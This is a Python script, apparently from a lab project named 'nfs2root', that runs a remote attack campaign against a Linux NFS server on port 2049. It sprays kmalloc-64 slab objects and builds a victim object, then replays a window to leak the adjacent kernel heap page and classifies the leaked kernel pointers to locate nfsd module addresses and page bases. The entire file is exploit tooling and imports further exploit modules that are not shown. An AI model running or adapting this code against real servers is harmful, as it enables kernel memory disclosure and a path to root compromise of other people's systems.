#!/usr/bin/env python3
"""hitcamp: remote (no kcore) single-victim campaign. Reproduces the claimed
'page+1 is a kmalloc-64 conn page' recipe and classifies the leaked page+1.

Reports: conns (cb in nfsd module range), nexts (qword0 canonical per 0x40
object), cbase votes (page base from in-page 0x40-aligned pointers), canon/nz.
Runs as root only to read slabinfo (decisions are slabinfo-free).
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
FIX = int(os.environ.get("HC_FIX", "2600"))
SPRAY = int(os.environ.get("HC_SPRAY", "0"))
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_KC", "0")
os.environ["SAC"] = os.environ.get("HC_SAC", "1")
os.environ["GUARD"] = os.environ.get("HC_GUARD", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import e1_tmpbuf as E      # noqa: E402
import tf2_chain as TC     # noqa: E402


def classify(page1):
    conns = 0
    nexts = 0
    canon = 0
    cbase = {}
    for o in range(0, len(page1) - 0x40 + 1, 0x40):
        cb = struct.unpack_from("<Q", page1, o + 0x28)[0]
        if 0xFFFFFFFFC0000000 <= cb < 0xFFFFFFFFD0000000:
            conns += 1
        w0 = struct.unpack_from("<Q", page1, o)[0]
        if 0xFFFF800000000000 <= w0 < 0xFFFFFF0000000000:
            nexts += 1
    for i in range(0, len(page1) - 8, 8):
        v = struct.unpack_from("<Q", page1, i)[0]
        if 0xFFFF800000000000 <= v < 0xFFFFFF0000000000:
            canon += 1
            off = v & 0xFFF
            if off % 0x40 == 0:
                cbase[v - off] = cbase.get(v - off, 0) + 1
    top = sorted(cbase.items(), key=lambda kv: -kv[1])[:2]
    return dict(conns=conns, nexts=nexts, canon=canon,
                nz=sum(1 for b in page1 if b),
                cbase=[(hex(b), n) for b, n in top])


def main():
    ch = T._new_chain()
    ch.fill96(why="hc")
    print("[hc] slab96=%r" % (TC.slabinfo().get("kmalloc-96"),), flush=True)
    if FIX:
        _s, made = E.spray_names(ch, FIX, tag=0x48430000, sock=ch.cn)
        print("[hc] names %d slab64=%r" %
              (made, TC.slabinfo().get("kmalloc-64")), flush=True)
    sid = T.build_victim(ch, None, index=96)
    print("[hc] built sid=%s" % sid.hex()[:12], flush=True)
    off, _b, info = T.wire_map(ch, sid)
    if not off:
        print("[hc] NO WIRE MAP %r" % (info,), flush=True)
        return 1
    ch.map_offsets(sid, off)
    idx = {o: i for i, o in off.items()}
    w, t = idx.get(0xF00), idx.get(0xF60)
    if w is None or t is None:
        print("[hc] no anchor pair", flush=True)
        return 1
    ch.arm_candidate(sid, w)
    blob, full = T.replay_window(ch, sid, t, label="hcwin")
    page1 = blob[0x1000 - (0xF60 + 0x47):]
    c = classify(page1)
    print("[hc] RESULT len=%d %s" % (len(page1), c), flush=True)
    try:
        T.store_sweep(ch, sid, w, Z.build_disarm(), "disarm", 1)
    except Exception:                                    # noqa: BLE001
        pass
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
